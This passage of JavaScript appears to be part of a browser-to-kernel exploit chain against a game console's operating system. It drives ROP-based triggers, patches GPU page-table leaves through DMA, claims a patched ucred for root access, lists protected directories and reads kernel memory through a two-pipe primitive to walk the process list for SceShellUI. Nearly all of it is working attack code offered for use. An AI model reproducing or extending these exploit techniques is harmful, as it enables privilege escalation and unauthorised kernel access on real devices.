probePost('p12fd-gpu-leaf-patch', `wr=0x${hex32(p12GpLeafWr)}|leafAddr=0x${p12GpuLeafAddr.toString(16)}|newLeaf=0x${p12GpuNewLeaf.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
// GPU DMA copy source page (modified security_flags page) -> COPY_VA (now mapped to sPhys)
p12_write_copy_cmd(p12_src_va, p12CopyVa, 0x1000);
p12_frame(54, p12GcL, 0xC0108102, p12_sub_va, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GpSub = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fd-gpu-dma-submit', `io=0x${hex32(p12GpSub)}|src=0x${p12_src_va.toString(16)}|dst=0x${p12CopyVa.toString(16)}|k1=${k1Count}`);
 p12fdSpin(150);
 p12WaitNs = 1000000000;
 p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
 const p12GpWait = stage_view.getUint32(RESULT_OFF, true);
 probePost('p12fd-gpu-dma-wait', `ns=0x${hex32(p12GpWait)}|wait=1s|k1=${k1Count}`);
 p12fdSpin(150);
 // Fast path fix: the 1s wait above was only for this GPU DMA wait.
 // Restore the 100ms wait used by all subsequent p12_setup_wait() calls.
 p12WaitNs = 100000000;
 stage_write64(stage_view, p12_ts_off, 0);
 stage_write64(stage_view, p12_ts_off + 8, p12WaitNs);
// consume the 8-byte fake-pipe write (resets cnt/in/out), then write back the original leaf
p12_frame(3, p12fdHitFd, stage.backing + 0x13610, 8);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GpDrainRd = stage_view.getUint32(RESULT_OFF, true);
const p12GpDrainVal = p12fdReadQ(0x13610);
p12_frame(4, p12fdHitFd, stage.backing + 0x13608, 8);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GpRestoreWr = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fd-gpu-leaf-restore', `drainRd=0x${hex32(p12GpDrainRd)}|drainVal=0x${p12GpDrainVal.toString(16)}|newOk=${p12GpDrainVal === p12GpuNewLeaf ? 1 : 0}|restoreWr=0x${hex32(p12GpRestoreWr)}|old=0x${p12GpuLeaf.toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
p12_frame(3, p12fdHitFd, stage.backing + 0x13618, 8);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12GpRestoreRd = stage_view.getUint32(RESULT_OFF, true);
const p12GpRestoreVal = p12fdReadQ(0x13618);
probePost('p12fd-gpu-leaf-verified', `rd=0x${hex32(p12GpRestoreRd)}|val=0x${p12GpRestoreVal.toString(16)}|expect=0x${p12GpuLeaf.toString(16)}|ok=${p12GpRestoreVal === p12GpuLeaf ? 1 : 0}|k1=${k1Count}`);
p12fdSpin(150);
const p12SrcFlagsNow = p12fdReadQ(p12_src_off + p12SfPageOff);
probePost('p12fd-gpu-srccheck', `srcFlags=0x${p12SrcFlagsNow.toString(16)}|want=0x${(p12SfFlags | 0x14n).toString(16)}|k1=${k1Count}`);
p12fdSpin(150);
if (!p12fdActiveRestored) { p12fdRestorePrepList([p12fdActive]); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12fdActiveRestored = true; }
probePost('p12fs-start', `uid_patched=1|gpu_write_ok=${(p12GpPayloadWr === 0x400 && p12GpLeafWr === 8 && p12GpRestoreWr === 8 && p12GpRestoreVal === p12GpuLeaf) ? 1 : 0}|k1=${k1Count}`);
// Filesystem route after ucred patch (root+caps): probe open() on key dirs; validate directory listing on /dev first.
// Path/scratch area: 0x13F00 path string, 0x13F80 basep qword, 0x10000..0x13EFF dirent buffer (all below p12_map_off >= 0x14000).
const p12fsSetPath = (str) => {
  for (let i = 0; i < str.length; i++) stage_raw[0x13F00 + i] = str.charCodeAt(i);
  stage_raw[0x13F00 + str.length] = 0;
};
const p12fsParseDir = (off, len) => {
  const names = [];
  let p = 0;
  for (let n = 0; n < 64 && p + 8 <= len; n++) {
    const reclen = stage_raw[off + p + 4] | (stage_raw[off + p + 5] << 8);
    const namlen = stage_raw[off + p + 7];
    if (reclen < 8 || p + reclen > len) break;
    let s = '';
    for (let i = 0; i < namlen && i < 64; i++) s += String.fromCharCode(stage_raw[off + p + 8 + i]);
    names.push(s);
    p += reclen;
  }
  return names;
};
p12fsSetPath('/dev');
p12_frame(5, stage.backing + 0x13F00, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsDevFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fs-open-dev', `fd=0x${hex32(p12FsDevFd)}|k1=${k1Count}`);
p12fsSetPath('/');
p12_frame(5, stage.backing + 0x13F00, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsRootFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fs-open-root', `fd=0x${hex32(p12FsRootFd)}|k1=${k1Count}`);
p12fsSetPath('/system');
p12_frame(5, stage.backing + 0x13F00, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsSystemFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fs-open-system', `fd=0x${hex32(p12FsSystemFd)}|k1=${k1Count}`);
p12fsSetPath('/user');
p12_frame(5, stage.backing + 0x13F00, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsUserFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fs-open-user', `fd=0x${hex32(p12FsUserFd)}|k1=${k1Count}`);
p12fsSetPath('/data');
p12_frame(5, stage.backing + 0x13F00, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsDataFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fs-open-data', `fd=0x${hex32(p12FsDataFd)}|k1=${k1Count}`);
p12fsSetPath('/app0');
p12_frame(5, stage.backing + 0x13F00, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsApp0Fd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fs-open-app0', `fd=0x${hex32(p12FsApp0Fd)}|k1=${k1Count}`);
p12fsSetPath('/tmp');
p12_frame(5, stage.backing + 0x13F00, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsTmpFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fs-open-tmp', `fd=0x${hex32(p12FsTmpFd)}|k1=${k1Count}`);
p12fsSetPath('/savedata0');
p12_frame(5, stage.backing + 0x13F00, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsSaveFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fs-open-savedata0', `fd=0x${hex32(p12FsSaveFd)}|k1=${k1Count}`);
p12fsSetPath('/av_contents');
p12_frame(5, stage.backing + 0x13F00, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsAvFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fs-open-av', `fd=0x${hex32(p12FsAvFd)}|k1=${k1Count}`);
// Validate getdirentries on /dev (known-allowed directory); no root listing yet (dead-end #361 hang risk).
stage_write64(stage_view, 0x13F80, 0n);
p12_frame(196, p12FsDevFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsDevRd = stage_view.getUint32(RESULT_OFF, true);
const p12FsDevNames = (p12FsDevRd > 0 && p12FsDevRd < 0x3f00) ? p12fsParseDir(0x10000, p12FsDevRd) : [];
probePost('p12fs-dirent-dev', `rd=0x${hex32(p12FsDevRd)}|n=${p12FsDevNames.length}|names=${p12FsDevNames.slice(0, 16).join(',')}|k1=${k1Count}`);
// /user and /av_contents opened successfully; list them to find Settings/config paths.
stage_write64(stage_view, 0x13F80, 0n);
p12_frame(196, p12FsUserFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsUserRd = stage_view.getUint32(RESULT_OFF, true);
const p12FsUserNames = (p12FsUserRd > 0 && p12FsUserRd < 0x3f00) ? p12fsParseDir(0x10000, p12FsUserRd) : [];
probePost('p12fs-dirent-user', `rd=0x${hex32(p12FsUserRd)}|n=${p12FsUserNames.length}|names=${p12FsUserNames.slice(0, 24).join(',')}|k1=${k1Count}`);
stage_write64(stage_view, 0x13F80, 0n);
p12_frame(196, p12FsAvFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsAvRd = stage_view.getUint32(RESULT_OFF, true);
const p12FsAvNames = (p12FsAvRd > 0 && p12FsAvRd < 0x3f00) ? p12fsParseDir(0x10000, p12FsAvRd) : [];
probePost('p12fs-dirent-av', `rd=0x${hex32(p12FsAvRd)}|n=${p12FsAvNames.length}|names=${p12FsAvNames.slice(0, 24).join(',')}|k1=${k1Count}`);
// /user has system + home; /user/system is the likely settings/config location.
p12fsSetPath('/user/system');
p12_frame(5, stage.backing + 0x13F00, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsUsysFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fs-open-usys', `fd=0x${hex32(p12FsUsysFd)}|k1=${k1Count}`);
stage_write64(stage_view, 0x13F80, 0n);
p12_frame(196, p12FsUsysFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsUsysRd = stage_view.getUint32(RESULT_OFF, true);
const p12FsUsysNames = (p12FsUsysRd > 0 && p12FsUsysRd < 0x3f00) ? p12fsParseDir(0x10000, p12FsUsysRd) : [];
probePost('p12fs-dirent-usys', `rd=0x${hex32(p12FsUsysRd)}|n=${p12FsUsysNames.length}|names=${p12FsUsysNames.slice(0, 24).join(',')}|k1=${k1Count}`);
p12fsSetPath('/user/home');
p12_frame(5, stage.backing + 0x13F00, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsUhomeFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fs-open-uhome', `fd=0x${hex32(p12FsUhomeFd)}|k1=${k1Count}`);
stage_write64(stage_view, 0x13F80, 0n);
p12_frame(196, p12FsUhomeFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsUhomeRd = stage_view.getUint32(RESULT_OFF, true);
const p12FsUhomeNames = (p12FsUhomeRd > 0 && p12FsUhomeRd < 0x3f00) ? p12fsParseDir(0x10000, p12FsUhomeRd) : [];
probePost('p12fs-dirent-uhome', `rd=0x${hex32(p12FsUhomeRd)}|n=${p12FsUhomeNames.length}|names=${p12FsUhomeNames.slice(0, 24).join(',')}|k1=${k1Count}`);
// User home has a single per-user dir; derive it from the listing instead of hardcoding a console ID.
p12fsSetPath('/user/home/' + (p12FsUhomeNames.find((n) => n !== '.' && n !== '..') || 'unknown'));
p12_frame(5, stage.backing + 0x13F00, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsUhidFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fs-open-uhid', `fd=0x${hex32(p12FsUhidFd)}|k1=${k1Count}`);
stage_write64(stage_view, 0x13F80, 0n);
p12_frame(196, p12FsUhidFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsUhidRd = stage_view.getUint32(RESULT_OFF, true);
const p12FsUhidNames = (p12FsUhidRd > 0 && p12FsUhidRd < 0x3f00) ? p12fsParseDir(0x10000, p12FsUhidRd) : [];
probePost('p12fs-dirent-uhid', `rd=0x${hex32(p12FsUhidRd)}|n=${p12FsUhidNames.length}|names=${p12FsUhidNames.slice(0, 24).join(',')}|k1=${k1Count}`);
p12fsSetPath('/user/system/webkit');
p12_frame(5, stage.backing + 0x13F00, 0, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsWkFd = stage_view.getUint32(RESULT_OFF, true);
probePost('p12fs-open-usyswk', `fd=0x${hex32(p12FsWkFd)}|k1=${k1Count}`);
stage_write64(stage_view, 0x13F80, 0n);
p12_frame(196, p12FsWkFd, stage.backing + 0x10000, 0x3f00, stage.backing + 0x13F80, 0);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12FsWkRd = stage_view.getUint32(RESULT_OFF, true);
const p12FsWkNames = (p12FsWkRd > 0 && p12FsWkRd < 0x3f00) ? p12fsParseDir(0x10000, p12FsWkRd) : [];
probePost('p12fs-dirent-usyswk', `rd=0x${hex32(p12FsWkRd)}|n=${p12FsWkNames.length}|names=${p12FsWkNames.slice(0, 24).join(',')}|k1=${k1Count}`);
// Reusable two-pipe kernel read test (switch hitFd between C and B; no dup).
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdActiveRestored = false;
const p12rtHdr = 0x13600;
const p12rtScr = 0x13620;
const p12rtOut = 0x13640;
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000010000000100n);
stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n);
stage_write64(stage_view, p12rtHdr + 0x10, p12SfAddr);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rtCWr1 = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x100);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rtBRd1 = stage_view.getUint32(RESULT_OFF, true);
const p12rtFlags1 = p12fdReadQ(p12rtOut);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rtCReset1 = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000004000000040n);
stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n);
stage_write64(stage_view, p12rtHdr + 0x10, p12SfAddr + 0x100n);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rtCWr2 = stage_view.getUint32(RESULT_OFF, true);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x40);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rtBRd2 = stage_view.getUint32(RESULT_OFF, true);
const p12rtQ2 = p12fdReadQ(p12rtOut);
probePost('p12rt-read', `cwr1=0x${hex32(p12rtCWr1)}|brd1=0x${hex32(p12rtBRd1)}|flags=0x${p12rtFlags1.toString(16)}|expect=0x${(p12SfFlags | 0x14n).toString(16)}|creset=0x${hex32(p12rtCReset1)}|cwr2=0x${hex32(p12rtCWr2)}|brd2=0x${hex32(p12rtBRd2)}|q2=0x${p12rtQ2.toString(16)}|k1=${k1Count}`);
// ALLPROC walk via reusable two-pipe read (hitFd switch C<->B; no dup).
const p12Allproc = p12SfAddr + 0x1b35e3cn;
const p12rtCStr = (off, max) => {
  let s = '';
  for (let i = 0; i < max; i++) { const c = stage_raw[off + i]; if (!c) break; s += (c >= 32 && c < 127) ? String.fromCharCode(c) : '?'; }
  return s;
};
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12rtCReset2 = stage_view.getUint32(RESULT_OFF, true);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000000800000008n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12Allproc);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n);
triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 8);
seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
const p12prFirst = p12fdReadQ(p12rtOut);
probePost('p12proc-allproc', `addr=0x${p12Allproc.toString(16)}|first=0x${p12prFirst.toString(16)}|ok=${p12FdOk(p12prFirst) ? 1 : 0}|creset2=0x${hex32(p12rtCReset2)}|k1=${k1Count}`);
const p12FastBoot = (p12Kslide === 0x4f2f0000n);
let p12shProc = 0n, p12shVm = 0n;
if (p12FastBoot) { p12shProc = 0xffff91ba8077c000n; p12shVm = 0xffff91b201784000n; }
let p12prCur = p12prFirst;
let p12prNext = 0n, p12prVm = 0n, p12prPid = 0, p12prComm = '';
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-1', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-2', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12prNext = p12fdReadQ(p12rtOut); p12prPid = stage_view.getUint32(p12rtOut + 0xbc, true); p12prVm = p12fdReadQ(p12rtOut + 0x200); p12prComm = p12rtCStr(p12rtOut + 0x5e4, 20);
probePost('p12proc-3', `proc=0x${p12prCur.toString(16)}|pid=0x${hex32(p12prPid)}|comm=${p12prComm}|next=0x${p12prNext.toString(16)}|vm=0x${p12prVm.toString(16)}|k1=${k1Count}`);
if (p12prComm === 'SceShellUI') { p12shProc = p12prCur; p12shVm = p12prVm; }
p12prCur = p12prNext;
}
if (!p12FastBoot && p12FdOk(p12prCur)) {
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x800n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtScr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
stage_write64(stage_view, p12rtHdr + 0x00, 0x0000070000000700n); stage_write64(stage_view, p12rtHdr + 0x08, 0x0000400000000000n); stage_write64(stage_view, p12rtHdr + 0x10, p12prCur);
p12_frame(4, p12fdHitFd, stage.backing + p12rtHdr, 0x18); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12fdWriteEntry(p12fdActive, p12fdPipeBuf + 0x400n); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn); p12_setup_wait(); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
p12_frame(3, p12fdHitFd, stage.backing + p12rtOut, 0x700); seed_result(RESULT_OFF); seed_result(SIGFAIL_OFF); setupSigCall(SIGRET_NO, stage.backing + UC_OFF); triggerK1(stage.backing + JMPBUF_ROP, targets.longjmp_fn);
